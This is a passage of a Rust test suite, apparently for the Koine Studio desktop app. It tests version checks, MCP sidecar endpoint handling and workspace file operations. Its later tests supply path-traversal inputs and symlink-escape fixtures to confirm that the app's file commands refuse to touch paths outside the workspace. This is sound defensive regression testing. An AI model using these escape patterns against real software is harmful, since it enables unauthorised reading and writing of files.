            .expect("find <Version> in Directory.Build.props");

        let tauri_conf = std::fs::read_to_string(format!("{manifest}/tauri.conf.json"))
            .expect("read tauri.conf.json");
        let tauri_version = tauri_conf
            .split_once("\"version\"")
            .and_then(|(_, rest)| rest.split_once(':'))
            .and_then(|(_, rest)| rest.split_once('"'))
            .and_then(|(_, rest)| rest.split_once('"'))
            .map(|(v, _)| v.to_string())
            .expect("find \"version\" in tauri.conf.json");

        assert_eq!(
            env!("CARGO_PKG_VERSION"),
            release,
            "Cargo.toml version must equal the Koine release version in Directory.Build.props \
             (both are bumped by release-please)"
        );
        assert_eq!(
            tauri_version, release,
            "tauri.conf.json version must equal the Koine release version in Directory.Build.props"
        );
    }

    // --- MCP endpoint scrape (pure) -----------------------------------------

    #[test]
    fn parse_mcp_endpoint_extracts_the_announced_url() {
        assert_eq!(
            parse_mcp_endpoint("[koine-mcp] http://127.0.0.1:50286/mcp").as_deref(),
            Some("http://127.0.0.1:50286/mcp")
        );
        // Tolerates a logger prefix before the tag and surrounding whitespace.
        assert_eq!(
            parse_mcp_endpoint("  warn: [koine-mcp]   http://127.0.0.1:1/mcp  ").as_deref(),
            Some("http://127.0.0.1:1/mcp")
        );
    }

    #[test]
    fn parse_mcp_endpoint_ignores_unrelated_lines() {
        // Kestrel's own startup log carries a URL but not the koine-mcp tag.
        assert_eq!(
            parse_mcp_endpoint("info: Now listening on: http://127.0.0.1:5000"),
            None
        );
        // The tag without a URL (e.g. a future status line) is not an endpoint.
        assert_eq!(parse_mcp_endpoint("[koine-mcp] starting"), None);
        assert_eq!(parse_mcp_endpoint(""), None);
    }

    #[test]
    fn mcp_launch_args_uses_the_requested_port() {
        // The configured default port is passed through verbatim as the last arg.
        assert_eq!(
            mcp_launch_args(56463),
            ["mcp", "--http", "--port", "56463"].map(String::from)
        );
        // Port 0 asks the OS to assign a free loopback port (the busy-port fallback path).
        assert_eq!(
            mcp_launch_args(0),
            ["mcp", "--http", "--port", "0"].map(String::from)
        );
    }

    // --- MCP sidecar teardown + cache reuse (#947) --------------------------
    //
    // `mcp_endpoint` caches the resolved endpoint so a repeat call reuses the running server without
    // re-spawning. `teardown_sidecar` is the shared teardown both `mcp_stop` and `mcp_endpoint`'s
    // port-change branch route through: it reaps the child, forgets the scraped URL, AND drops the
    // cached `info` — WITHOUT taking `state.resolving` (its callers already hold that lock). The tests
    // drive the helper against a bare `McpState::default()` (no real `Child` is needed to prove the
    // cache clears), matching the codebase convention of testing the `&McpState`/pure seams rather than
    // the Tauri-`State` command wrappers.

    #[test]
    fn teardown_sidecar_clears_cached_info_and_endpoint() {
        let state = McpState::default();
        // Simulate a resolved + cached sidecar (the fields `mcp_endpoint` populates on a live server).
        *state.info.lock().unwrap() = Some(McpEndpointInfo {
            url: "http://127.0.0.1:7900/mcp".into(),
            requested_port: 7900,
            fallback: false,
        });
        *state.endpoint.lock().unwrap() = Some("http://127.0.0.1:7900/mcp".into());

        teardown_sidecar(&state);

        assert!(
            state.info.lock().unwrap().is_none(),
            "teardown must drop the cached endpoint info so the next resolve starts clean"
        );
        assert!(
            state.endpoint.lock().unwrap().is_none(),
            "teardown must forget the scraped URL"
        );
        assert!(
            state.child.lock().unwrap().is_none(),
            "teardown must leave no child running"
        );
    }

    #[test]
    fn cached_endpoint_reused_only_on_exact_nonfallback_match() {
        // A resolved, non-fallback server on port 7900.
        let info = McpEndpointInfo {
            url: "http://127.0.0.1:7900/mcp".into(),
            requested_port: 7900,
            fallback: false,
        };
        // Same port asked again ⇒ reuse the running server verbatim (the happy path — no regression).
        assert!(can_reuse_cached_endpoint(&info, 7900));
        // A DIFFERENT port (the JSON-apply path, #947) ⇒ must NOT reuse; the sidecar has to move.
        assert!(!can_reuse_cached_endpoint(&info, 7901));
    }

    #[test]
    fn cached_fallback_endpoint_is_never_reused() {
        // A busy-port fallback: requested 7900 but the sidecar bound an OS-assigned port instead.
        let fb = McpEndpointInfo {
            url: "http://127.0.0.1:50123/mcp".into(),
            requested_port: 7900,
            fallback: true,
        };
        // Even when asked for the SAME requested port, a lingering fallback is never reused via
        // THIS predicate — it stays the pure non-fallback matcher. `mcp_endpoint` now reuses a
        // same-port fallback while the port is still busy via the separate `endpoint_action`
        // decision (see its truth table below), not by loosening this one.
        assert!(!can_reuse_cached_endpoint(&fb, 7900));
        assert!(!can_reuse_cached_endpoint(&fb, 7901));
    }

    #[test]
    fn port_zero_wildcard_reuses_a_running_nonfallback_server() {
        // A `0` (OS-assigned) request means "reuse whatever concrete port is already running", so a
        // live non-fallback server matches (the wildcard guard from the spec's port-0 note).
        let info = McpEndpointInfo {
            url: "http://127.0.0.1:7900/mcp".into(),
            requested_port: 7900,
            fallback: false,
        };
        assert!(can_reuse_cached_endpoint(&info, 0));
    }

    #[test]
    fn requested_port_is_free_detects_a_free_port() {
        // Bind an ephemeral port so we know it's busy for the duration of the listener.
        let listener = std::net::TcpListener::bind((std::net::Ipv4Addr::LOCALHOST, 0)).unwrap();
        let port = listener.local_addr().unwrap().port();

        assert!(
            !requested_port_is_free(port),
            "the port is bound by `listener`, so it must read as busy"
        );

        drop(listener);

        // Dropping a `TcpListener` closes the socket, but the OS may not release the port from its
        // internal bind table before the very next syscall — under CI load this is a genuine kernel
        // scheduling race, not a logic bug in `requested_port_is_free()` (which already documents its
        // own point-in-time TOCTOU limitation). Poll with a bounded budget instead of asserting on a
        // single immediate check; still fails loudly if the port never frees.
        let freed = (0..20).any(|_| {
            if requested_port_is_free(port) {
                true
            } else {
                std::thread::sleep(std::time::Duration::from_millis(20));
                false
            }
        });
        assert!(
            freed,
            "the port was released, so it must eventually read as free"
        );

        // `0` is the OS-assigned wildcard, never a concrete "freed" port.
        assert!(!requested_port_is_free(0));
    }

    #[test]
    fn endpoint_action_truth_table() {
        let exact = McpEndpointInfo {
            url: "http://127.0.0.1:7900/mcp".into(),
            requested_port: 7900,
            fallback: false,
        };
        // Non-fallback exact match ⇒ Reuse, regardless of `port_is_free` (unused on this branch).
        assert_eq!(endpoint_action(&exact, 7900, false), EndpointAction::Reuse);

        let fb = McpEndpointInfo {
            url: "http://127.0.0.1:50123/mcp".into(),
            requested_port: 7900,
            fallback: true,
        };
        // Fallback for the SAME port, still busy ⇒ Reuse (the churn fix this issue adds).
        assert_eq!(endpoint_action(&fb, 7900, false), EndpointAction::Reuse);
        // Fallback for the SAME port, now free ⇒ Teardown (self-heal onto the real port).
        assert_eq!(endpoint_action(&fb, 7900, true), EndpointAction::Teardown);
        // Fallback for a DIFFERENT port (the JSON-apply move path) ⇒ Teardown, whatever `port_is_free` says.
        assert_eq!(endpoint_action(&fb, 7901, false), EndpointAction::Teardown);
        assert_eq!(endpoint_action(&fb, 7901, true), EndpointAction::Teardown);
        // Port 0 (wildcard) against a fallback ⇒ Teardown — #947's wildcard semantics are out of scope.
        assert_eq!(endpoint_action(&fb, 0, false), EndpointAction::Teardown);
    }

    // --- sidecar launcher selection (pure) ----------------------------------

    #[test]
    fn pick_koine_launcher_prefers_env_override() {
        let l = pick_koine_launcher(Some("/opt/koine".into()), Some(PathBuf::from("/app/koine")));
        assert_eq!(l, KoineLauncher::Bin(PathBuf::from("/opt/koine")));
    }

    #[test]
    fn pick_koine_launcher_uses_bundled_when_no_env() {
        let l = pick_koine_launcher(None, Some(PathBuf::from("/app/koine")));
        assert_eq!(l, KoineLauncher::Bin(PathBuf::from("/app/koine")));
    }

    #[test]
    fn pick_koine_launcher_falls_back_to_dev_dll() {
        assert_eq!(pick_koine_launcher(None, None), KoineLauncher::DevDll);
    }

    // Regression (#955 follow-up, the real desktop "LSP not started"): the gitignored zero-byte
    // `binaries/koine-<triple>` placeholder (required by tauri_build's externalBin existence check)
    // is copied next to the dev executable as `koine`, where the old `is_file()` probe picked it as
    // the bundled sidecar — shadowing the Debug-DLL fallback and making every spawn fail EACCES.
    #[test]
    fn launchable_sidecar_rejects_the_zero_byte_placeholder() {
        let dir =
            std::env::temp_dir().join(format!("koine_studio_sidecar_test_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let stub = dir.join("koine");
        std::fs::write(&stub, b"").unwrap();

        assert_eq!(launchable_sidecar(stub), None);

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn launchable_sidecar_accepts_a_nonempty_binary() {
        let dir = std::env::temp_dir().join(format!(
            "koine_studio_sidecar_real_test_{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let bin = dir.join("koine");
        std::fs::write(&bin, b"#!/bin/sh\n").unwrap();

        assert_eq!(launchable_sidecar(bin.clone()), Some(bin));

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn launchable_sidecar_rejects_a_missing_file() {
        let p = std::env::temp_dir().join(format!(
            "koine_studio_sidecar_missing_{}",
            std::process::id()
        ));
        let _ = std::fs::remove_file(&p);
        assert_eq!(launchable_sidecar(p), None);
    }

    // --- workspace filesystem tests -----------------------------------------

    #[test]
    fn list_koi_files_recurses_sorts_and_skips_bin() {
        // Unique-ish temp root derived from the pid (no Instant/SystemTime).
        let root =
            std::env::temp_dir().join(format!("koine_studio_fs_test_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root); // clean any stale leftover
        let nested = root.join("contexts");
        let bin = root.join("bin");
        std::fs::create_dir_all(&nested).unwrap();
        std::fs::create_dir_all(&bin).unwrap();

        std::fs::write(root.join("billing.koi"), "context Billing {}").unwrap();
        std::fs::write(nested.join("orders.KOI"), "context Orders {}").unwrap();
        std::fs::write(bin.join("skip.koi"), "context Skip {}").unwrap();
        std::fs::write(root.join("notes.txt"), "not a koi file").unwrap();

        let files = list_koi_files(root.to_string_lossy().into_owned()).unwrap();

        // Sorted by rel_path; forward-slashed; bin/ excluded; .txt excluded.
        let rels: Vec<&str> = files.iter().map(|f| f.rel_path.as_str()).collect();
        assert_eq!(rels, vec!["billing.koi", "contexts/orders.KOI"]);

        // Names and absolute paths are populated.
        assert_eq!(files[0].name, "billing.koi");
        assert_eq!(files[1].name, "orders.KOI");
        assert!(files[0].path.ends_with("billing.koi"));
        assert!(std::path::Path::new(&files[1].path).is_absolute());

        // No skipped file leaked through.
        assert!(!files.iter().any(|f| f.rel_path.contains("bin/")));

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn list_koi_files_errors_on_missing_dir() {
        let missing = std::env::temp_dir()
            .join(format!("koine_studio_missing_{}", std::process::id()))
            .to_string_lossy()
            .into_owned();
        assert!(list_koi_files(missing).is_err());
    }

    #[test]
    fn read_and_write_text_file_round_trip() {
        let path = std::env::temp_dir().join(format!("koine_studio_rw_{}.koi", std::process::id()));
        let body = "context Demo {\n  value Money\n}\n";
        write_text_file(path.to_string_lossy().into_owned(), body.to_string()).unwrap();
        let got = read_text_file(path.to_string_lossy().into_owned()).unwrap();
        assert_eq!(got, body);
        let _ = std::fs::remove_file(&path);
    }

    // --- explorer-tree + mutation tests -------------------------------------

    #[test]
    fn list_entries_nests_dirs_and_koi_skips_bin_and_sorts_folders_first() {
        let root =
            std::env::temp_dir().join(format!("koine_studio_entries_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root); // clean any stale leftover
        let contexts = root.join("contexts");
        let empty = root.join("empty");
        let bin = root.join("bin");
        std::fs::create_dir_all(&contexts).unwrap();
        std::fs::create_dir_all(&empty).unwrap();
        std::fs::create_dir_all(&bin).unwrap();

        std::fs::write(root.join("billing.koi"), "context Billing {}").unwrap();
        std::fs::write(contexts.join("orders.KOI"), "context Orders {}").unwrap();
        std::fs::write(bin.join("skip.koi"), "context Skip {}").unwrap();
        std::fs::write(root.join("notes.txt"), "not a koi file").unwrap();

        let tree = list_entries(root.to_string_lossy().into_owned()).unwrap();

        // Folders first (alpha), then files: contexts/, empty/, billing.koi.
        // bin/ skipped entirely; notes.txt (non-.koi) excluded.
        let names: Vec<&str> = tree.iter().map(|e| e.name.as_str()).collect();
        assert_eq!(names, vec!["contexts", "empty", "billing.koi"]);

        // Directories carry Some(children); files carry None.
        assert_eq!(tree[0].kind, "dir");
        assert!(tree[0].children.is_some());
        assert_eq!(tree[2].kind, "file");
        assert!(tree[2].children.is_none());

        // The empty directory is still present, with an empty child list.
        assert_eq!(tree[1].name, "empty");
        assert_eq!(tree[1].children.as_ref().unwrap().len(), 0);

        // The nested .koi is reachable, with a forward-slashed rel_path and an
        // absolute token.
        let nested = &tree[0].children.as_ref().unwrap()[0];
        assert_eq!(nested.name, "orders.KOI");
        assert_eq!(nested.rel_path, "contexts/orders.KOI");
        assert!(std::path::Path::new(&nested.token).is_absolute());

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn list_dir_lists_immediate_children_of_any_extension_folders_first() {
        let root =
            std::env::temp_dir().join(format!("koine_studio_listdir_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let adr = root.join("docs").join("adr");
        std::fs::create_dir_all(&adr).unwrap();
        std::fs::create_dir_all(adr.join("archive")).unwrap();
        std::fs::write(adr.join("0002-second.md"), "# 2. Second").unwrap();
        std::fs::write(adr.join("0001-first.md"), "# 1. First").unwrap();
        std::fs::write(adr.join("README.txt"), "not markdown, still listed").unwrap();

        let entries =
            list_dir(root.to_string_lossy().into_owned(), "docs/adr".to_string()).unwrap();

        // Flat, single-level listing: folder first (alpha), then files (alpha) — of ANY extension.
        let names: Vec<&str> = entries.iter().map(|e| e.name.as_str()).collect();
        assert_eq!(
            names,
            vec!["archive", "0001-first.md", "0002-second.md", "README.txt"]
        );

        // No recursion: every node carries children: None (even the directory).
        assert!(entries.iter().all(|e| e.children.is_none()));
        assert_eq!(entries[0].kind, "dir");
        assert_eq!(entries[1].kind, "file");

        // rel_path is forward-slashed and rooted at the opened folder; token is absolute.
        assert_eq!(entries[1].rel_path, "docs/adr/0001-first.md");
        assert!(std::path::Path::new(&entries[1].token).is_absolute());

        // A missing directory is an Err (the frontend treats it as "no docs yet").
        assert!(list_dir(root.to_string_lossy().into_owned(), "docs/nope".to_string()).is_err());
        // A traversal rel_path is rejected up front.
        assert!(list_dir(root.to_string_lossy().into_owned(), "../escape".to_string()).is_err());

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn create_file_and_folder_write_to_disk_and_return_absolute_paths() {
        let root = std::env::temp_dir().join(format!("koine_studio_create_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        let folder = root.to_string_lossy().into_owned();

        // create_file makes intermediate dirs and returns the absolute path.
        let file_token = create_file(
            folder.clone(),
            "contexts/billing.koi".to_string(),
            "context Billing {}".to_string(),
        )
        .unwrap();
        assert!(std::path::Path::new(&file_token).is_absolute());
        assert!(file_token.ends_with("billing.koi"));
        assert_eq!(
            std::fs::read_to_string(&file_token).unwrap(),
            "context Billing {}"
        );

        // create_file errors if the target already exists.
        assert!(create_file(
            folder.clone(),
            "contexts/billing.koi".to_string(),
            String::new()
        )
        .is_err());

        // create_folder makes a (nested) directory and returns the absolute path.
        let folder_token = create_folder(folder, "contexts/nested/deep".to_string()).unwrap();
        assert!(std::path::Path::new(&folder_token).is_absolute());
        assert!(std::path::Path::new(&folder_token).is_dir());

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn rename_entry_renames_on_disk() {
        let root = std::env::temp_dir().join(format!("koine_studio_rename_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        let src = root.join("old.koi");
        std::fs::write(&src, "context Old {}").unwrap();

        let new_token = rename_entry(
            root.to_string_lossy().into_owned(),
            src.to_string_lossy().into_owned(),
            "new.koi".to_string(),
        )
        .unwrap();

        assert!(new_token.ends_with("new.koi"));
        assert!(std::path::Path::new(&new_token).exists());
        assert!(!src.exists());
        assert_eq!(
            std::fs::read_to_string(&new_token).unwrap(),
            "context Old {}"
        );

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn delete_entry_removes_a_directory_recursively() {
        let root = std::env::temp_dir().join(format!("koine_studio_delete_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let nested = root.join("contexts");
        std::fs::create_dir_all(&nested).unwrap();
        std::fs::write(nested.join("orders.koi"), "context Orders {}").unwrap();

        delete_entry(
            root.to_string_lossy().into_owned(),
            nested.to_string_lossy().into_owned(),
        )
        .unwrap();
        assert!(!nested.exists());
        // The parent (root) is untouched.
        assert!(root.exists());

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn move_entry_with_copy_leaves_the_source() {
        let root = std::env::temp_dir().join(format!("koine_studio_move_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        let src = root.join("billing.koi");
        std::fs::write(&src, "context Billing {}").unwrap();
        let dest_folder = root.to_string_lossy().into_owned();

        // copy = true duplicates: both source and destination exist afterwards.
        let dest_token = move_entry(
            root.to_string_lossy().into_owned(),
            src.to_string_lossy().into_owned(),
            dest_folder,
            "contexts/billing.koi".to_string(),
            true,
        )
        .unwrap();

        assert!(dest_token.ends_with("billing.koi"));
        assert!(std::path::Path::new(&dest_token).exists());
        assert!(src.exists()); // source left intact on a copy
        assert_eq!(
            std::fs::read_to_string(&dest_token).unwrap(),
            "context Billing {}"
        );

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn move_entry_without_copy_relocates_the_entry() {
        let root =
            std::env::temp_dir().join(format!("koine_studio_move_rel_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        let src = root.join("orders.koi");
        std::fs::write(&src, "context Orders {}").unwrap();

        // copy = false MOVES: the source is gone, the destination has the bytes.
        let dest_token = move_entry(
            root.to_string_lossy().into_owned(),
            src.to_string_lossy().into_owned(),
            root.to_string_lossy().into_owned(),
            "contexts/orders.koi".to_string(),
            false,
        )
        .unwrap();

        assert!(!src.exists()); // source removed on a move
        assert!(std::path::Path::new(&dest_token).exists());
        assert_eq!(
            std::fs::read_to_string(&dest_token).unwrap(),
            "context Orders {}"
        );

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn move_entry_rejects_an_existing_destination() {
        let root =
            std::env::temp_dir().join(format!("koine_studio_move_clash_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        let src = root.join("a.koi");
        let occupied = root.join("b.koi");
        std::fs::write(&src, "AAA").unwrap();
        std::fs::write(&occupied, "BBB").unwrap();

        let err = move_entry(
            root.to_string_lossy().into_owned(),
            src.to_string_lossy().into_owned(),
            root.to_string_lossy().into_owned(),
            "b.koi".to_string(),
            false,
        )
        .unwrap_err();
        assert!(err.contains("already exists"), "got: {err}");
        // Both files untouched by the rejected move.
        assert_eq!(std::fs::read_to_string(&occupied).unwrap(), "BBB");
        assert_eq!(std::fs::read_to_string(&src).unwrap(), "AAA");

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn scan_skips_only_below_root_not_an_ancestor_named_bin() {
        // A workspace whose own path sits under a `bin/` ancestor must still be scanned: the
        // skip filter only applies to segments BELOW the opened root.
        let outer = std::env::temp_dir().join(format!("koine_bin_anc_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&outer);
        let root = outer.join("bin").join("models"); // 'bin' is an ANCESTOR of the opened root
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("orders.koi"), "context Orders {}").unwrap();

        let files = list_koi_files(root.to_string_lossy().into_owned()).unwrap();
        assert_eq!(
            files
                .iter()
                .map(|f| f.rel_path.as_str())
                .collect::<Vec<_>>(),
            vec!["orders.koi"]
        );
        let tree = list_entries(root.to_string_lossy().into_owned()).unwrap();
        assert_eq!(
            tree.iter().map(|e| e.name.as_str()).collect::<Vec<_>>(),
            vec!["orders.koi"]
        );

        let _ = std::fs::remove_dir_all(&outer);
    }

    #[test]
    fn scan_skips_node_modules_subtree() {
        let root = std::env::temp_dir().join(format!("koine_nm_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let nm = root.join("node_modules").join("pkg");
        std::fs::create_dir_all(&nm).unwrap();
        std::fs::write(root.join("keep.koi"), "context Keep {}").unwrap();
        std::fs::write(nm.join("skip.koi"), "context Skip {}").unwrap();

        let files = list_koi_files(root.to_string_lossy().into_owned()).unwrap();
        assert_eq!(
            files
                .iter()
                .map(|f| f.rel_path.as_str())
                .collect::<Vec<_>>(),
            vec!["keep.koi"]
        );
        assert!(!list_entries(root.to_string_lossy().into_owned())
            .unwrap()
            .iter()
            .any(|e| e.name == "node_modules"));

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn mutations_reject_path_traversal() {
        let root = std::env::temp_dir().join(format!("koine_trav_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        let folder = root.to_string_lossy().into_owned();
        let f = root.join("a.koi");
        std::fs::write(&f, "x").unwrap();

        assert!(create_file(folder.clone(), "../escape.koi".into(), "x".into()).is_err());
        assert!(create_folder(folder.clone(), "../escape".into()).is_err());
        assert!(rename_entry(
            folder.clone(),
            f.to_string_lossy().into_owned(),
            "..".into()
        )
        .is_err());
        assert!(move_entry(
            folder.clone(),
            f.to_string_lossy().into_owned(),
            folder,
            "../escape.koi".into(),
            true
        )
        .is_err());
        // The escaping target was never created in the parent of the workspace.
        assert!(!root.parent().unwrap().join("escape.koi").exists());

        let _ = std::fs::remove_dir_all(&root);
    }

    // --- containment for the caller-supplied relative-path sinks (#1942) ------
    //
    // `is_safe_relpath` is purely LEXICAL: it rejects `..`, an absolute path and an empty name
    // without ever touching the filesystem. That makes it necessary but NOT sufficient — a
    // component that is a SYMLINK pointing out of the workspace is one perfectly ordinary
    // `Normal` component, so it sails straight through the lexical screen and the `join` that
    // follows lands outside the opened folder. That is exactly the shape of CVE-2026-27976 (a
    // symlink inside a Zed extension archive turned into an arbitrary file write), and it is why
    // all four of these sinks resolve through `crate::paths::contained_path` instead.
    //
    // The four tests below plant such a symlink and drive each sink through it; the positive
    // counterparts prove this is containment, not symlink-phobia — a link that lands back INSIDE
    // the workspace still works, and its resolved location is what gets used.
    //
    // Unix-gated because the setup needs `std::os::unix::fs::symlink`; the Windows CI leg still
    // compiles (and runs) everything else in this module, including the lexical-screen test that
    // follows them.

    /// A workspace root plus a sibling directory that is OFF-LIMITS to it, both under `temp_dir()`
    /// and removed on Drop.
    ///
    /// Layout:
    /// ```text
    /// <base>/root            the opened workspace folder
    /// <base>/root/docs       an ordinary in-workspace directory
    /// <base>/root/inner  ->  <base>/root/docs      a legitimate link that stays inside
    /// <base>/root/link   ->  <base>/outside        the escape
    /// <base>/outside         must never be read from or written to
    /// ```
    #[cfg(unix)]
    struct EscapeFixture {
        base: PathBuf,
    }

    #[cfg(unix)]
    impl EscapeFixture {
        fn new(tag: &str) -> Self {
            static COUNTER: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
            let n = COUNTER.fetch_add(1, Ordering::SeqCst);
            let base = std::env::temp_dir().join(format!(
                "koine_escape_{tag}_{}_{}",
                std::process::id(),
                n
            ));
            let _ = std::fs::remove_dir_all(&base);
            std::fs::create_dir_all(base.join("root").join("docs")).unwrap();
            std::fs::create_dir_all(base.join("outside")).unwrap();
            let f = EscapeFixture { base };
            std::os::unix::fs::symlink(f.outside(), f.root().join("link")).unwrap();
            std::os::unix::fs::symlink(f.root().join("docs"), f.root().join("inner")).unwrap();
            f
        }

        fn root(&self) -> PathBuf {
            self.base.join("root")
        }

        fn outside(&self) -> PathBuf {
            self.base.join("outside")
        }

        /// The opened workspace as the `String` these commands take.
        fn folder(&self) -> String {
            self.root().to_string_lossy().into_owned()
        }
    }

    #[cfg(unix)]
    impl Drop for EscapeFixture {
        fn drop(&mut self) {
            // `remove_dir_all` unlinks symlinks rather than following them, so tearing the fixture
            // down cannot delete whatever `link` points at.
            let _ = std::fs::remove_dir_all(&self.base);
        }
    }

    #[cfg(unix)]
    #[test]
    fn list_dir_refuses_a_symlink_that_leaves_the_workspace() {
        let f = EscapeFixture::new("listdir");
        std::fs::write(f.outside().join("secret.md"), "s3cret").unwrap();
        std::fs::write(f.root().join("docs").join("note.md"), "note").unwrap();

        // The escape: `link` is one ordinary component to a lexical check, but it resolves outside.
        // (Matched rather than `unwrap_err`-ed: `FsEntry` is a serialization type with no `Debug`,
        // and naming what leaked makes a failure here read as the security regression it is.)
        let err = match list_dir(f.folder(), "link".to_string()) {
            Ok(entries) => panic!(
                "listing `link` escaped the workspace and returned {:?}",
                entries.iter().map(|e| e.name.as_str()).collect::<Vec<_>>()
            ),
            Err(e) => e,
        };
        assert!(err.contains("invalid path: link"), "got: {err}");
        // Nothing from outside the workspace may appear in ANY listing of it.
        for rel in ["", "docs", "inner"] {
            if let Ok(entries) = list_dir(f.folder(), rel.to_string()) {
                assert!(
                    !entries.iter().any(|e| e.name == "secret.md"),
                    "an outside entry leaked into the listing of {rel:?}"
                );
            }
        }

        // Containment, not symlink-phobia: a link that lands back INSIDE still lists, and its
        // entries are reported at their resolved, in-workspace rel_path.
        let entries = list_dir(f.folder(), "inner".to_string()).unwrap();
        assert_eq!(
            entries.iter().map(|e| e.name.as_str()).collect::<Vec<_>>(),
            vec!["note.md"]
        );
        assert_eq!(entries[0].rel_path, "docs/note.md");

        // ...and an ordinary relative path is unaffected.
        let entries = list_dir(f.folder(), "docs".to_string()).unwrap();
        assert_eq!(entries[0].rel_path, "docs/note.md");
    }

    #[cfg(unix)]
    #[test]
    fn create_file_refuses_a_symlink_that_leaves_the_workspace() {
        let f = EscapeFixture::new("createfile");

        let err =
            create_file(f.folder(), "link/pwned.koi".to_string(), "boom".to_string()).unwrap_err();
        assert!(err.contains("invalid path: link/pwned.koi"), "got: {err}");
        // The write did not happen THROUGH the link either.
        assert!(!f.outside().join("pwned.koi").exists());

        // The in-workspace link still works, and the returned token is the resolved location.
        let token = create_file(
            f.folder(),
            "inner/ok.koi".to_string(),
            "context Ok {}".to_string(),
        )
        .unwrap();
        assert!(f.root().join("docs").join("ok.koi").is_file());
        assert!(std::path::Path::new(&token).is_absolute());
        assert_eq!(std::fs::read_to_string(&token).unwrap(), "context Ok {}");
    }

    #[cfg(unix)]
    #[test]
    fn create_folder_refuses_a_symlink_that_leaves_the_workspace() {
        let f = EscapeFixture::new("createfolder");

        let err = create_folder(f.folder(), "link/pwned".to_string()).unwrap_err();
        assert!(err.contains("invalid path: link/pwned"), "got: {err}");
        assert!(!f.outside().join("pwned").exists());

        // The in-workspace link still works.
        let token = create_folder(f.folder(), "inner/nested".to_string()).unwrap();
        assert!(f.root().join("docs").join("nested").is_dir());
        assert!(std::path::Path::new(&token).is_dir());
    }

    #[cfg(unix)]
    #[test]
    fn move_entry_refuses_a_symlink_that_leaves_the_workspace() {
        let f = EscapeFixture::new("move");
        let src = f.root().join("a.koi");
        std::fs::write(&src, "context A {}").unwrap();

        let err = move_entry(
            f.folder(),
            src.to_string_lossy().into_owned(),
            f.folder(),
            "link/pwned.koi".to_string(),
            true,
        )
        .unwrap_err();
        assert!(err.contains("invalid path: link/pwned.koi"), "got: {err}");
        assert!(!f.outside().join("pwned.koi").exists());
        assert!(src.exists(), "the rejected move must not touch the source");

        // The in-workspace link still works.
        let dest = move_entry(
            f.folder(),
            src.to_string_lossy().into_owned(),
            f.folder(),
            "inner/moved.koi".to_string(),
            false,
        )
        .unwrap();
        assert!(f.root().join("docs").join("moved.koi").is_file());
        assert_eq!(std::fs::read_to_string(&dest).unwrap(), "context A {}");
        assert!(!src.exists());
    }

    // --- containment for the explorer token commands (#1957) ------------------
    //
    // `rename_entry`, `delete_entry` and `move_entry` take an ABSOLUTE token. Each one must refuse a
    // token that is not inside the root it is handed, and leave the disk exactly as it was.

    /// Run every token command against `token` under `root` and require each to refuse, with `victim`
    /// (the file the hostile token reaches) still intact and nothing planted in the workspace.
    fn assert_token_refused(
        root: &std::path::Path,
        token: &std::path::Path,
        victim: &std::path::Path,
    ) {
        let r = root.to_string_lossy().into_owned();
        let t = token.to_string_lossy().into_owned();

        let err = rename_entry(r.clone(), t.clone(), "renamed.koi".into()).unwrap_err();
        assert!(err.contains("invalid path"), "rename_entry({t}): {err}");
        let err = delete_entry(r.clone(), t.clone()).unwrap_err();
        assert!(err.contains("invalid path"), "delete_entry({t}): {err}");
        for copy in [true, false] {
            let err =
                move_entry(r.clone(), t.clone(), r.clone(), "stolen.koi".into(), copy).unwrap_err();
            assert!(
                err.contains("invalid path"),
                "move_entry({t}, copy={copy}): {err}"
            );
        }

        assert_eq!(
            std::fs::read_to_string(victim).unwrap(),
            "secret",
            "{t} reached the victim"
        );
        assert!(
            !root.join("stolen.koi").exists(),
            "{t} planted a copy in the workspace"
        );
        assert!(
            !victim.with_file_name("renamed.koi").exists(),
            "{t} renamed the victim"
        );
    }

    /// `<base>/root` (the workspace) beside `<base>/outside/secret.koi` and the prefix-sibling
    /// `<base>/root-evil/secret.koi`, which a string-prefix check would wrongly call "inside".
    fn token_fixture(tag: &str) -> PathBuf {
        let base = std::env::temp_dir().join(format!("koine_token_{tag}_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(base.join("root")).unwrap();
        for dir in ["outside", "root-evil"] {
            std::fs::create_dir_all(base.join(dir)).unwrap();
            std::fs::write(base.join(dir).join("secret.koi"), "secret").unwrap();
        }
        base
    }

    #[test]
    fn token_commands_refuse_an_absolute_token_outside_the_root() {
        let base = token_fixture("outside");
        let root = base.join("root");
        for dir in ["outside", "root-evil"] {
            let victim = base.join(dir).join("secret.koi");
            assert_token_refused(&root, &victim, &victim);
